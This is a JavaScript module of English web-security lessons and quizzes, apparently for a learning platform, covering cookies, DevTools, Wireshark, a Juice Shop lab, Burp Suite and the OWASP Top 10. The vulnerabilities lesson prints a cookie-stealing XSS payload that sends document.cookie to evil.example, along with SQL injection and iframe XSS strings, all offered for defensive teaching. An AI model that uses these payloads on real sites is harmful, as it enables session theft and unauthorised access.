import { analogy, note, warn, deep, os, todo } from './blocks.js';

// Courses "How the web works" and "Security in practice" (same ids as websec.de.js)
export const WEBSEC_EN = [
  /* ============================================================ */
  {
    id: 'web-sessions', level: 'web', icon: '🍪', color: '#ff5c9a', minutes: 14,
    title: 'Cookies, sessions & login',
    summary: 'How a website remembers that you are logged in – and how attackers exploit exactly that.',
    body: `
<h2 id="stateless">HTTP has no memory</h2>
<p>Every HTTP request stands on its own (see the lesson "HTTP &amp; TLS"). On the second request the server no longer knows you were just there. Yet your basket stays full and you stay logged in. How?</p>
${analogy('At the theatre you hand in your coat and get a token with the number 42. The cloakroom does not know you – but it knows 42. Whoever holds the token gets the coat.')}

<h2 id="cookies">Cookies</h2>
<p>A <strong>cookie</strong> is such a token. The server sends it with a response, the browser puts it in its cookie jar and automatically sends it along with <em>every</em> further request to that site:</p>
<pre class="code"><span class="k">← HTTP/1.1 200 OK</span>
Set-Cookie: session=8f3a91c2; HttpOnly; Secure; SameSite=Lax
<span class="k">→ GET /account HTTP/1.1</span>
Cookie: session=8f3a91c2</pre>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Attribute</th><th>Protects against</th></tr>
<tr><td><code>HttpOnly</code></td><td>JavaScript cannot read the cookie → XSS cannot steal it</td></tr>
<tr><td><code>Secure</code></td><td>Only sent over HTTPS → no eavesdropping on open Wi-Fi</td></tr>
<tr><td><code>SameSite=Lax</code></td><td>Not sent with requests from other sites → protects against CSRF</td></tr>
<tr><td><code>Max-Age</code> / <code>Expires</code></td><td>Lifetime; without it the cookie disappears when the browser closes</td></tr>
</table></div>

<h2 id="sessions">Sessions</h2>
<p>With a <strong>session</strong> the cookie only holds a long random number, the <em>session ID</em>. Everything that belongs to it (who you are, your basket) is stored on the server. So the ID is worth as much as your password: whoever has it <em>is</em> you as far as the server is concerned. That is called <strong>session hijacking</strong>.</p>
<p>Try it: log in, open your account, then let an injected script try to steal the cookie – once with and once without <code>HttpOnly</code>.</p>
<div data-widget="session"></div>

<h2 id="auth">Login done right</h2>
<p><strong>Authentication</strong> means "who are you?" (login). <strong>Authorisation</strong> means "what may you do?" (may you see order no. 1234?). <em>The server</em> must check both, on every request.</p>
<ul>
<li><strong>Never store passwords in plain text.</strong> Servers store only a slow, salted <em>hash</em> (bcrypt, Argon2). If the database is stolen, the passwords are not readable right away.</li>
<li><strong>Two-factor authentication (2FA/MFA):</strong> even with a stolen password the attacker lacks the code from your phone or the hardware key.</li>
<li><strong>Logout deletes the session on the server</strong>, not just the cookie in the browser.</li>
</ul>
${note('Many modern apps use <strong>tokens</strong> such as JWT (JSON Web Token) instead of session IDs. They carry the data themselves and are signed by the server. Same principle: whoever holds the token is logged in.')}

${deep('CSRF: when another site clicks in your name', `
<p>Without SameSite the browser would also send your cookie when <em>evil.example</em> secretly submits a form to <em>bank.example/transfer</em>. The bank would see a genuine, logged-in request. That is <strong>cross-site request forgery</strong>. Protection: <code>SameSite</code> cookies plus a secret CSRF token in every form.</p>`)}
${deep('Why password hashes must be slow', `
<p>A normal hash like SHA-256 is fast on purpose: a graphics card computes billions per second. An attacker with stolen hashes simply tries every dictionary password. bcrypt and Argon2 are deliberately slow and memory-hungry, so guessing takes years instead of minutes. The <strong>salt</strong> (a random value per user) makes identical passwords produce different hashes.</p>`)}
`,
    checks: [
      { after: 'stateless', q: 'Why does a website need cookies to keep you logged in?', a: ['Because HTTP remembers nothing between two requests', 'Because TLS requires it', 'Because the browser would crash otherwise'], c: 0, why: 'HTTP is stateless. The cookie ties the separate requests to your session.' },
      { after: 'cookies', q: 'Which attribute stops JavaScript from reading the cookie?', a: ['HttpOnly', 'Secure', 'Max-Age'], c: 0, why: 'HttpOnly hides the cookie from document.cookie. Secure only makes sure it travels over HTTPS.' },
      { after: 'sessions', q: 'An attacker has your session ID. What can they do?', a: ['Pose as you without knowing your password', 'Only see your user name', 'Nothing, they also need the password'], c: 0, why: 'To the server, the session ID is the proof that you are logged in.' },
      { after: 'auth', q: 'How should a server store passwords?', a: ['As a slow, salted hash (e.g. Argon2)', 'Encrypted with a key', 'In plain text, but in a protected database'], c: 0, why: 'A hash cannot be reversed. Slow and salted makes it robust against brute-force guessing too.' },
    ],
    quiz: [
      { q: 'What is the difference between authentication and authorisation?', a: ['None', 'Authentication checks who you are; authorisation what you may do', 'Authorisation is login, authentication logout', 'The browser does authentication, the server authorisation'], c: 1, why: 'First "who?", then "may they do this?". The server checks both.' },
      { q: 'Why should logging out delete the session on the server?', a: ['So that a stolen copy of the cookie becomes worthless', 'So the browser gets faster', 'Because of cookie banners', 'It need not'], c: 0, why: 'If only the browser deletes the cookie, a stolen copy keeps working.' },
      { q: 'Which cookie attribute helps against CSRF?', a: ['HttpOnly', 'SameSite', 'Path', 'Domain'], c: 1, why: 'SameSite stops the cookie from being sent with requests started by other sites.' },
      { q: 'What protects your account if your password appears in a data breach?', a: ['A long password', 'Two-factor authentication', 'HttpOnly', 'Incognito mode'], c: 1, why: 'With 2FA the attacker lacks the second factor even though they know the password.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'web-devtools', level: 'web', icon: '🛠️', color: '#ff5c9a', minutes: 12,
    title: 'Browser developer tools',
    summary: 'See every request, cookie and script of a website yourself – using PacketCraft as the example.',
    body: `
<h2 id="open">Opening the DevTools</h2>
<p>Every desktop browser has built-in <strong>developer tools</strong>. They show what a website really does: which requests it sends, what it stores and which errors occur. For security people this is the first tool, even before Burp.</p>
${os({
  win: `<p><b>Chrome, Edge, Firefox:</b> <kbd>F12</kbd> or <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd>. Right-click an element → "Inspect" jumps straight to its HTML.</p>`,
  mac: `<p><b>Chrome, Edge, Firefox:</b> <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd>.</p><p><b>Safari:</b> first enable it under Safari → Settings → Advanced → "Show features for web developers". Then <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd> too.</p>`,
  linux: `<p><b>Chrome, Chromium, Firefox:</b> <kbd>F12</kbd> or <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd>.</p>`,
})}
${note('Phones have no DevTools. Do this lesson on a computer – or read it now and try it later.')}

<h2 id="network">The Network tab</h2>
<p>Open the <strong>Network</strong> tab and reload the page. Every row is an HTTP request. Click one and you see:</p>
<ul>
<li><strong>Headers:</strong> method, URL, status code, all request and response headers (including <code>Cookie</code> and <code>Set-Cookie</code>).</li>
<li><strong>Response / Preview:</strong> what the server sent back.</li>
<li><strong>Timing:</strong> how long DNS, connecting, TLS and waiting took.</li>
</ul>
<p>Useful tick boxes: "Preserve log" (keep the log across page loads) and "Disable cache". Right-click → "Copy as cURL" copies a request as a terminal command.</p>
${analogy('The Network tab is your browser\'s outbox and inbox: every letter with sender, recipient, contents and delivery time.')}

<h2 id="storage">Storage: cookies and local storage</h2>
<p>The <strong>Application</strong> tab (Chrome/Edge) or <strong>Storage</strong> tab (Firefox) shows everything a site keeps in your browser. PacketCraft, for example, stores your progress in <em>local storage</em> under the key <code>packetcraft.v2</code>: XP, streak, finished lessons.</p>
${warn('Everything in the browser can be changed by the user. Give yourself 99,999 XP there and PacketCraft believes you – it is your own progress after all. A bank that stored your balance in the browser and trusted it would have a huge problem. Rule: <b>the server must never trust the client.</b>')}

<h2 id="console">The console</h2>
<p>In the <strong>Console</strong> tab you can run JavaScript right inside the page:</p>
<pre class="code"><span class="k">&gt;</span> document.cookie                      <span class="c">// cookies without HttpOnly</span>
<span class="k">&gt;</span> localStorage.getItem('packetcraft.v2')
<span class="k">&gt;</span> document.querySelectorAll('a').length  <span class="c">// how many links does the page have?</span></pre>
${warn('If someone gives you code to "paste into the console" for a free bonus, it is almost always an attack (self-XSS): the code runs with your login and can, for example, take over your account.')}

<h2 id="tasks">Your tasks</h2>
${todo('devtools', ['Opened the DevTools on this page', 'Reloaded the page in the Network tab and clicked a request with status 200', 'Found the local storage entry <code>packetcraft.v2</code>', 'Ran <code>location.hostname</code> in the console', 'Looked at a request without HTTPS on <a href="http://neverssl.com" target="_blank" rel="noopener">neverssl.com</a>'])}

${deep('Elements tab: change HTML live', `
<p>In the <strong>Elements</strong> tab (Inspector) you can change any HTML element, e.g. a price in a shop or remove a <code>disabled</code> attribute from a button. That only changes <em>your</em> view. But if the server does not check whether the button was really allowed to be pressed, you have found a vulnerability. Many bug bounty finds start exactly like this.</p>`)}
`,
    checks: [
      { after: 'open', q: 'How do you open the DevTools in Chrome on Windows?', a: ['F12', 'Ctrl + D', 'Alt + F4'], c: 0, why: 'F12 or Ctrl+Shift+I. On a Mac ⌘+⌥+I.' },
      { after: 'network', q: 'Where do you see a request\'s status code?', a: ['In the Network tab under Headers', 'In the console', 'In local storage'], c: 0, why: 'The Network tab shows every request with method, URL, status and headers.' },
      { after: 'storage', q: 'A website stores your discount in local storage and trusts it. What is the problem?', a: ['The user can simply change the value', 'Local storage is too small', 'None'], c: 0, why: 'Everything in the browser is under the user\'s control. Important values must be checked by the server.' },
    ],
    quiz: [
      { q: 'Which DevTools tab shows cookies and local storage?', a: ['Console', 'Application or Storage', 'Performance', 'Sources'], c: 1, why: 'Chrome calls it Application, Firefox Storage.' },
      { q: 'What does "Copy as cURL" do?', a: ['Copies the request as a terminal command', 'Copies the website', 'Clears the cache', 'Saves a screenshot'], c: 0, why: 'That way you can rebuild and modify a request exactly in the terminal.' },
      { q: 'Someone writes: "Paste this code into the console to get free coins." What is it?', a: ['A nice trick', 'An attack (self-XSS) that runs code with your login', 'A browser update', 'Harmless because it is only the console'], c: 1, why: 'Code in the console runs with all the rights of the logged-in page.' },
      { q: 'Why do developer tools not work in a phone browser?', a: ['Mobile browsers do not have them built in', 'They are forbidden there', 'Phones do not use HTTP', 'They work just the same'], c: 0, why: 'You can connect a phone by USB to the DevTools on a computer, but they are not built into the phone.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'wireshark', level: 'web', icon: '🦈', color: '#ff5c9a', minutes: 15,
    title: 'Wireshark: capture your own traffic',
    summary: 'Record and filter real packets from your computer: DNS, the TCP handshake, HTTP and what TLS hides.',
    body: `
<h2 id="what">What Wireshark does</h2>
<p><strong>Wireshark</strong> records every packet your network card sends or receives and takes it apart layer by layer: Ethernet, IP, TCP, HTTP. Everything you learned in the other lessons, you see here for real. You already practised this on a small scale in the game <a href="#/play/sniffer">Packet Sniffer</a>.</p>
${warn('Only capture traffic that is yours: your computer, your home network. On other networks (school, work, café) capturing without permission is illegal.')}

<h2 id="install">Install it</h2>
${os({
  win: `<p>Download the installer from <a href="https://www.wireshark.org/download.html" target="_blank" rel="noopener">wireshark.org</a>. Let it install <b>Npcap</b> too – that is the driver that grabs the packets.</p>`,
  mac: `<p>Download the <code>.dmg</code> from <a href="https://www.wireshark.org/download.html" target="_blank" rel="noopener">wireshark.org</a> (Apple Silicon or Intel). In the opened image also run <b>"Install ChmodBPF"</b>, otherwise Wireshark is not allowed to capture.</p>`,
  linux: `<pre class="code"><span class="k">$</span> sudo apt install wireshark          <span class="c"># answer "allow non-superusers?" with Yes</span>
<span class="k">$</span> sudo usermod -aG wireshark $USER    <span class="c"># then log out and back in once</span></pre>`,
})}

<h2 id="capture">Your first capture</h2>
<ol>
<li>Open Wireshark and double-click the active interface (the one with the wiggly line, usually Wi-Fi or Ethernet).</li>
<li>Open a page in your browser, e.g. <code>http://neverssl.com</code>.</li>
<li>Click the red square at the top to stop.</li>
</ol>
<p>Now you have thousands of packets. The trick is the <strong>display filter</strong> in the bar at the top:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Filter</th><th>Shows</th></tr>
<tr><td><code>dns</code></td><td>all DNS queries and answers</td></tr>
<tr><td><code>http</code></td><td>unencrypted HTTP</td></tr>
<tr><td><code>tcp.port == 443</code></td><td>HTTPS traffic</td></tr>
<tr><td><code>ip.addr == 192.168.1.1</code></td><td>everything from or to this IP</td></tr>
<tr><td><code>tcp.flags.syn == 1 &amp;&amp; tcp.flags.ack == 0</code></td><td>only connection starts (first SYN)</td></tr>
<tr><td><code>tls.handshake.extensions_server_name</code></td><td>which domains were visited over HTTPS</td></tr>
</table></div>

<h2 id="follow">Following a conversation</h2>
<p>Right-click an HTTP packet → <strong>Follow → TCP Stream</strong>. Wireshark reassembles the whole conversation: your request in red, the server's answer in blue. With <code>neverssl.com</code> you can read the complete HTML – just like anyone else on the same open Wi-Fi.</p>
<p>Do the same with an HTTPS site: you see the TCP handshake, the TLS handshake and then only "Application Data" – unreadable. But the <strong>domain name</strong> is in plain text in the TLS <em>Client Hello</em> (SNI). That is why your Wi-Fi operator knows <em>which</em> sites you visit, but not <em>what</em> you do there.</p>
${analogy('HTTPS is a sealed envelope: the postman sees the address, but not the letter.')}

<h2 id="tasks">Your tasks</h2>
${todo('wireshark', ['Installed Wireshark and started a capture', 'Found the DNS query for a website with the filter <code>dns</code>', 'Spotted the TCP handshake (SYN, SYN-ACK, ACK) of a connection', 'Followed the TCP stream for neverssl.com and read the HTML', 'Found the domain name in the Client Hello of an HTTPS site'])}

${deep('Capture filters vs display filters', `
<p>Display filters (at the top) only hide packets; everything is still recorded. <strong>Capture filters</strong> (set before starting, BPF syntax like tcpdump) do not record everything in the first place, e.g. <code>port 53</code> or <code>host 192.168.1.20</code>. On busy links that saves memory. On servers without a desktop you use <code>sudo tcpdump -i eth0 -w capture.pcap port 443</code> and open the file in Wireshark later.</p>`)}
${deep('Decrypting TLS traffic (your own)', `
<p>Browsers can write their session keys to a file when the environment variable <code>SSLKEYLOGFILE</code> is set. Add that file in Wireshark (Preferences → Protocols → TLS) and you see HTTPS in plain text too – but only for your own browser, because only you have the keys.</p>`)}
`,
    checks: [
      { after: 'what', q: 'When may you capture network traffic?', a: ['On your own network or with explicit permission', 'On any open Wi-Fi', 'Always, if you only watch'], c: 0, why: 'Intercepting other people\'s traffic is a crime. Practise on your own devices.' },
      { after: 'capture', q: 'Which display filter shows only traffic from and to 10.0.0.5?', a: ['ip.addr == 10.0.0.5', 'host = 10.0.0.5', 'dns 10.0.0.5'], c: 0, why: 'ip.addr matches the source or the destination address.' },
      { after: 'follow', q: 'What does someone on the same Wi-Fi see when you visit an HTTPS site?', a: ['The domain name, but not the content', 'Everything, including passwords', 'Nothing at all'], c: 0, why: 'The domain is in plain text in the SNI of the TLS handshake; the content is encrypted.' },
    ],
    quiz: [
      { q: 'Which packet pattern is a TCP connection being set up?', a: ['SYN, SYN-ACK, ACK', 'GET, 200, FIN', 'DNS query, DNS answer', 'ARP, ARP reply'], c: 0, why: 'The three-way handshake from the lesson "TCP & UDP".' },
      { q: 'What is "Follow → TCP Stream" for?', a: ['It reassembles a whole conversation in readable form', 'It blocks the connection', 'It speeds up recording', 'It decrypts TLS'], c: 0, why: 'The individual packets are joined into request and response.' },
      { q: 'What does Wireshark need on Windows to capture packets?', a: ['Npcap', 'WSL', 'Docker', 'A Google admin account'], c: 0, why: 'Npcap is the driver that hands packets to Wireshark.' },
      { q: 'How do you capture packets on a server without a desktop?', a: ['With tcpdump, then open the .pcap in Wireshark later', 'Not at all', 'With ping', 'With the browser'], c: 0, why: 'tcpdump writes the same pcap format that Wireshark reads.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'hack-lab', level: 'security', icon: '🧪', color: '#8b7bff', minutes: 15,
    title: 'Hacking legally: your own lab',
    summary: 'What is allowed and what is not – and how to start the deliberately vulnerable OWASP Juice Shop with Docker.',
    body: `
<h2 id="law">Rules first</h2>
<p>Hacking skills are like a lock pick: fine for your own door, a crime for your neighbour's. Most countries have laws against unauthorised access to computer systems, intercepting data and even preparing such attacks (for example the UK Computer Misuse Act, the US CFAA or §§ 202a–202c of the German criminal code).</p>
<ul>
<li>✅ Your own computers, VMs and deliberately vulnerable practice apps</li>
<li>✅ Platforms such as TryHackMe, Hack The Box, PortSwigger Academy – they explicitly invite you</li>
<li>✅ Bug bounty programmes, but only within the stated <em>scope</em></li>
<li>❌ The school website, the neighbour's router, "just having a look" at a company</li>
</ul>
${warn('"I only wanted to show it was insecure" does not protect you from prosecution. Without written permission: hands off. If you stumble on a vulnerability, report it through the company\'s official security contact (often in <code>/.well-known/security.txt</code>) without exploiting it further.')}

<h2 id="docker">Docker in two minutes</h2>
<p><strong>Docker</strong> starts ready-made programs in containers (more in the lesson "Docker &amp; Kubernetes networking"). Instead of laboriously installing a vulnerable app, you download it with one command and throw it away just as quickly afterwards.</p>
${os({
  win: `<p>Install <a href="https://www.docker.com/products/docker-desktop/" target="_blank" rel="noopener">Docker Desktop</a>. It sets up WSL 2 and asks for one reboot. Then start Docker Desktop and open PowerShell.</p>`,
  mac: `<p>Install <a href="https://www.docker.com/products/docker-desktop/" target="_blank" rel="noopener">Docker Desktop</a> – the Apple Silicon or Intel version. Start it, wait until the whale in the menu bar stops moving, then open the terminal.</p>`,
  linux: `<pre class="code"><span class="k">$</span> sudo apt install docker.io
<span class="k">$</span> sudo usermod -aG docker $USER   <span class="c"># then log out and back in</span>
<span class="k">$</span> docker run hello-world          <span class="c"># test</span></pre><p>This also works nicely inside your Ubuntu VM from the Linux lesson – then the lab is doubly isolated.</p>`,
})}

<h2 id="juice">Start the Juice Shop</h2>
<p>The <strong>OWASP Juice Shop</strong> is an online shop that deliberately contains over 100 vulnerabilities. It is <em>the</em> practice app of the security world:</p>
<pre class="code"><span class="k">$</span> docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop</pre>
<p>Then open <code>http://localhost:3000</code> in your browser. Stop it with <kbd>Ctrl</kbd>+<kbd>C</kbd>; thanks to <code>--rm</code> everything is gone afterwards.</p>
${note('<code>127.0.0.1:3000</code> instead of just <code>3000</code> is deliberate: the vulnerable shop is then reachable only from your own computer, not by everyone on your Wi-Fi.')}
${analogy('The Juice Shop is a training dummy in martial arts: it is built to be hit.')}

<h2 id="score">The first challenge</h2>
<p>The Juice Shop has a hidden <strong>Score Board</strong> page listing every challenge. Finding it is the first one! Hint: look through the JavaScript files in the DevTools ("Sources" or "Debugger" tab) and search for "score". Or guess the URL.</p>
${todo('juice', ['Installed Docker and <code>docker run hello-world</code> worked', 'Started the Juice Shop with <code>-p 127.0.0.1:3000:3000</code>', 'Opened <code>http://localhost:3000</code> in the browser', 'Found the Score Board', 'Stopped the Juice Shop with <kbd>Ctrl</kbd>+<kbd>C</kbd>'])}

${deep('More practice targets', `
<p>Once you are through the Juice Shop there is more: <strong>DVWA</strong> (Damn Vulnerable Web App, classic PHP bugs), <strong>WebGoat</strong> (Java, with lessons), and for whole machines the VMs on <strong>VulnHub</strong> or the boxes on <strong>Hack The Box</strong>. All of them are explicitly made to be attacked.</p>`)}
`,
    checks: [
      { after: 'law', q: 'May you test your school website for vulnerabilities if you do not break anything?', a: ['No, not without written permission', 'Yes, if you change nothing', 'Yes, schools are public'], c: 0, why: 'Unauthorised access alone is a crime, whatever the intention.' },
      { after: 'docker', q: 'Why use Docker for a practice lab?', a: ['The app is there with one command and gone without a trace afterwards', 'Docker makes apps secure', 'Docker is a virus scanner'], c: 0, why: 'Containers start and get deleted quickly. They do not make the vulnerable app secure, though.' },
      { after: 'juice', q: 'Why start the Juice Shop with -p 127.0.0.1:3000:3000?', a: ['So only your own computer can reach it', 'So it loads faster', 'Because port 3000 is otherwise forbidden'], c: 0, why: 'Without 127.0.0.1 the port listens on every interface, including your Wi-Fi.' },
    ],
    quiz: [
      { q: 'What is the OWASP Juice Shop?', a: ['A real online shop', 'A deliberately vulnerable practice app', 'A virus scanner', 'A firewall'], c: 1, why: 'It was built to practise web attacks legally.' },
      { q: 'You stumble on a vulnerability at a company. What is right?', a: ['Exploit it to prove it', 'Post it on social media', 'Report it via the official security contact without exploiting it further', 'Download data as evidence'], c: 2, why: 'Responsible disclosure: report, do not exploit.' },
      { q: 'What does `--rm` do in docker run?', a: ['The container is deleted when it stops', 'It deletes every file on the computer', 'It starts as root', 'It removes the network connection'], c: 0, why: 'That way no old containers are left behind.' },
      { q: 'Where do many companies publish their contact for security reports?', a: ['/.well-known/security.txt', '/robots.txt', '/admin', '/etc/passwd'], c: 0, why: 'security.txt is a standard (RFC 9116) for exactly this purpose.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'burp', level: 'security', icon: '🕵️', color: '#8b7bff', minutes: 15,
    title: 'Burp Suite: intercepting requests',
    summary: 'A proxy between browser and server: stop requests, read them, change them and send them again.',
    body: `
<h2 id="proxy">The idea: a proxy in the middle</h2>
<p><strong>Burp Suite</strong> sits as a <em>proxy</em> between your browser and the server. Every request passes through Burp first. There you can stop it, read it and change it before it continues. It is a "man in the middle" – except that you are the one in the middle.</p>
${analogy('Imagine every letter you post first lands on your own desk. You may open it, cross something out and seal it again. That is what Burp does with HTTP requests.')}
<p>Why is that so powerful? The website may check in the browser that you can only order 1 to 10 items. But in Burp you simply send <code>-5</code>. If the server does not check that <em>itself</em>, you have found a vulnerability.</p>

<h2 id="setup">Setting up</h2>
<ol>
<li>Download and install <a href="https://portswigger.net/burp/communitydownload" target="_blank" rel="noopener">Burp Suite Community Edition</a> (free, for Windows, Mac and Linux).</li>
<li>Start it → "Temporary project" → "Use Burp defaults".</li>
<li><strong>Proxy</strong> tab → <strong>Intercept</strong> → <strong>Open browser</strong>. This opens a built-in Chromium that is already configured – no certificate fiddling needed.</li>
<li>Start the Juice Shop (previous lesson) and open <code>http://localhost:3000</code> in that browser.</li>
</ol>

<h2 id="intercept">Intercept and modify</h2>
<p>Turn <strong>Intercept on</strong> and log in to the Juice Shop with anything. Burp stops the request:</p>
<pre class="code"><span class="k">POST /rest/user/login HTTP/1.1</span>
Host: localhost:3000
Content-Type: application/json

{"email":"test@test.com","password":"secret"}</pre>
<p>You can now edit the text directly and click <strong>Forward</strong>. <strong>Drop</strong> discards the request. Turn Intercept off again afterwards, or every page hangs.</p>

<h2 id="repeater">Repeater: the same request 100 times</h2>
<p>The <strong>HTTP history</strong> tab lists every request. Right-click → <strong>Send to Repeater</strong> (<kbd>Ctrl</kbd>/<kbd>⌘</kbd>+<kbd>R</kbd>). In Repeater you change the request and send it with <strong>Send</strong> as often as you like – the response appears on the right immediately.</p>
<p><strong>Exercise "someone else's basket":</strong> create an account in the Juice Shop, put something in the basket and open it. In the history you find <code>GET /rest/basket/6</code> (the number is your basket ID). Send it to Repeater and change the number to <code>1</code>. Do you see another customer's basket? Then you have just found <strong>broken access control</strong> – number one of the OWASP Top 10.</p>
${note('This kind of bug is also called <strong>IDOR</strong> (insecure direct object reference): the server hands out an object based only on its ID, without checking whether it belongs to you.')}

<h2 id="tasks">Your tasks</h2>
${todo('burp', ['Installed Burp Suite Community and opened the Burp browser', 'Intercepted and read the Juice Shop login request', 'Sent a request to Repeater and resent it', 'Saw another customer\'s basket (IDOR)'])}

${deep('Intruder, Decoder and friends', `
<p>Burp has more tools: <strong>Intruder</strong> sends a request automatically with many variations (e.g. password lists – throttled in the Community edition), <strong>Decoder</strong> converts Base64, URL encoding and hex, <strong>Comparer</strong> shows the differences between two responses. The free alternative to Burp is <strong>OWASP ZAP</strong>.</p>`)}
`,
    checks: [
      { after: 'proxy', q: 'Why is it a vulnerability if only the browser checks the input?', a: ['With a proxy the request can be changed after the check', 'Browsers check incorrectly', 'It is not'], c: 0, why: 'Everything that leaves the browser can be modified. The server must check for itself.' },
      { after: 'intercept', q: 'What does "Forward" do in Burp?', a: ['Sends the (modified) request on to the server', 'Deletes the request', 'Saves the page'], c: 0, why: 'Forward lets the held request continue; Drop discards it.' },
      { after: 'repeater', q: 'You change /rest/basket/6 to /rest/basket/1 and see someone else\'s basket. What is this bug called?', a: ['IDOR / broken access control', 'SQL injection', 'XSS'], c: 0, why: 'The server does not check whether the requested object belongs to you.' },
    ],
    quiz: [
      { q: 'What is Burp Suite at its core?', a: ['A virus scanner', 'A proxy that can intercept and modify HTTP traffic', 'A password manager', 'A web server'], c: 1, why: 'Burp sits between browser and server.' },
      { q: 'What is Repeater for?', a: ['Modifying a request and resending it as often as you like', 'Reloading pages automatically', 'Capturing packets on the wire', 'Storing passwords'], c: 0, why: 'Ideal for trying out how the server reacts to changed input.' },
      { q: 'How do you prevent IDOR?', a: ['Hide the IDs', 'Check on the server, for every request, that the object belongs to the user', 'Use HTTPS only', 'Clear the browser cache'], c: 1, why: 'Random IDs only make guessing harder. The authorisation check on the server is the real protection.' },
      { q: 'What is the free open-source alternative to Burp called?', a: ['Wireshark', 'OWASP ZAP', 'Nmap', 'Metasploit'], c: 1, why: 'ZAP (Zed Attack Proxy) is an intercepting proxy too.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'web-vulns', level: 'security', icon: '💉', color: '#8b7bff', minutes: 15,
    title: 'The most common web vulnerabilities',
    summary: 'Understand SQL injection, XSS and broken access control, try them yourself and prevent them properly.',
    body: `
<h2 id="top10">The OWASP Top 10</h2>
<p>The <strong>OWASP Top 10</strong> is the best-known list of the most common web risks. In the 2021 edition the top places go to <strong>Broken Access Control</strong>, <strong>Cryptographic Failures</strong> and <strong>Injection</strong>. Three kinds of bugs show up again and again – let us look at them.</p>
${analogy('Almost all web vulnerabilities share the same cause: the application trusts something the user controls. An input, an ID, a cookie.')}

<h2 id="sqli">SQL injection</h2>
<p>Many apps build database queries by simply pasting the input into a string:</p>
<pre class="code">"SELECT * FROM users WHERE email = '" + email + "' AND password = '" + pass + "'"</pre>
<p>If someone types <code>' OR 1=1--</code> as their e-mail, it becomes:</p>
<pre class="code">SELECT * FROM users WHERE email = '' OR 1=1<span class="c">--' AND password = '...'</span></pre>
<p>The <code>'</code> ends the string, <code>OR 1=1</code> is always true, and <code>--</code> turns the rest (the password check) into a comment. Result: every user, and the app logs you in as the first one – often the admin. Try it:</p>
<div data-widget="sqli"></div>
<p><strong>Protection:</strong> <em>prepared statements</em> (parameterised queries). The query and the data are sent to the database separately, so input can never become SQL code. Switch it on in the lab above.</p>

<h2 id="xss">Cross-site scripting (XSS)</h2>
<p>With XSS an attacker smuggles JavaScript into a page that then runs in <em>other</em> users' browsers. Example: a comment field stores the input and shows it unfiltered. The attacker comments:</p>
<pre class="code">&lt;img src=x onerror="fetch('https://evil.example/?c='+document.cookie)"&gt;</pre>
<p>Everyone who opens the page sends their cookies to the attacker (see the lesson "Cookies, sessions &amp; login").</p>
<ul>
<li><strong>Protection 1:</strong> always <em>encode</em> output: <code>&lt;</code> becomes <code>&amp;lt;</code>, and it is just text. Modern frameworks (React, Vue, Angular) do this automatically.</li>
<li><strong>Protection 2:</strong> <code>HttpOnly</code> cookies, so scripts cannot read the session.</li>
<li><strong>Protection 3:</strong> a <em>Content Security Policy</em> (CSP) that only allows scripts from permitted sources.</li>
</ul>

<h2 id="access">Broken access control</h2>
<p>The most common bug of all: the server does not check whether you are allowed to do something. Examples: <code>/rest/basket/1</code> shows anyone's basket (IDOR, see the Burp lesson), <code>/admin</code> is only hidden from the menu but not protected, or a normal user can simply send <code>"role":"admin"</code> with a request.</p>
${warn('"Nobody sees the link" is no protection. Attackers read the JavaScript, guess URLs and try IDs. Every request must be checked for authorisation on the server.')}

<h2 id="juice">Try it in the Juice Shop</h2>
<p>With your lab from two lessons ago you can practise all of this for real. The matching challenges on the Score Board:</p>
${todo('vulns', ['<b>Login Admin:</b> log in as admin with SQL injection in the e-mail field', '<b>DOM XSS:</b> make the search run <code>&lt;iframe src="javascript:alert(&#96;xss&#96;)"&gt;</code>', '<b>View Basket:</b> look at another customer\'s basket', '<b>Admin Section:</b> find the hidden admin page'])}

${deep('The other places in the Top 10', `
<p>In short: <strong>Cryptographic Failures</strong> (unencrypted data, weak hashes), <strong>Insecure Design</strong> (security never thought through), <strong>Security Misconfiguration</strong> (default passwords, open admin panels, verbose error messages), <strong>Vulnerable and Outdated Components</strong> (old libraries with known bugs), <strong>Identification and Authentication Failures</strong> (no protection against password guessing, weak sessions), <strong>Software and Data Integrity Failures</strong>, <strong>Logging and Monitoring Failures</strong> (attacks go unnoticed) and <strong>SSRF</strong> (the server can be tricked into fetching internal addresses).</p>`)}
`,
    checks: [
      { after: 'top10', q: 'What is the common cause of almost all web vulnerabilities?', a: ['The app trusts data the user controls', 'Servers that are too slow', 'Missing HTTPS'], c: 0, why: 'Inputs, IDs and cookies come from the user and must be checked on the server.' },
      { after: 'sqli', q: 'What reliably prevents SQL injection?', a: ['Prepared statements', 'A long password', 'HTTPS'], c: 0, why: 'With parameterised queries the input always stays data and is never executed as SQL.' },
      { after: 'xss', q: 'Where does the injected code run in XSS?', a: ['In the victims\' browsers', 'On the database server', 'In the router'], c: 0, why: 'XSS attacks the users of a page, not the server directly.' },
      { after: 'access', q: 'The admin page is merely removed from the menu. Is it protected?', a: ['No, anyone who knows or guesses the URL gets in', 'Yes, without a link nobody finds it', 'Yes, because of HTTPS'], c: 0, why: 'Hiding is not protection. The server must check every request for authorisation.' },
    ],
    quiz: [
      { q: 'What does the `--` in `\' OR 1=1--` do?', a: ['It turns the rest of the SQL query into a comment', 'It subtracts 1', 'It ends the connection', 'It is a typo'], c: 0, why: 'In SQL, -- starts a comment. So the password check disappears.' },
      { q: 'Which measure helps against XSS?', a: ['Encode output and set a Content Security Policy', 'Prepared statements', 'Longer session IDs', 'Block port 443'], c: 0, why: 'Encoded output is shown as text instead of executed as code; CSP limits which scripts may run.' },
      { q: 'Which risk is number 1 in the OWASP Top 10 (2021)?', a: ['SQL injection', 'Broken access control', 'XSS', 'DDoS'], c: 1, why: 'Missing or wrong authorisation checks are the most widespread.' },
      { q: 'An error message shows the user "SQL syntax error near ...". Why is that bad?', a: ['It reveals that the input ends up in the SQL', 'It only looks unprofessional', 'It slows the site down', 'It is not bad'], c: 0, why: 'Detailed errors are a security misconfiguration and help attackers.' },
    ],
  },
];
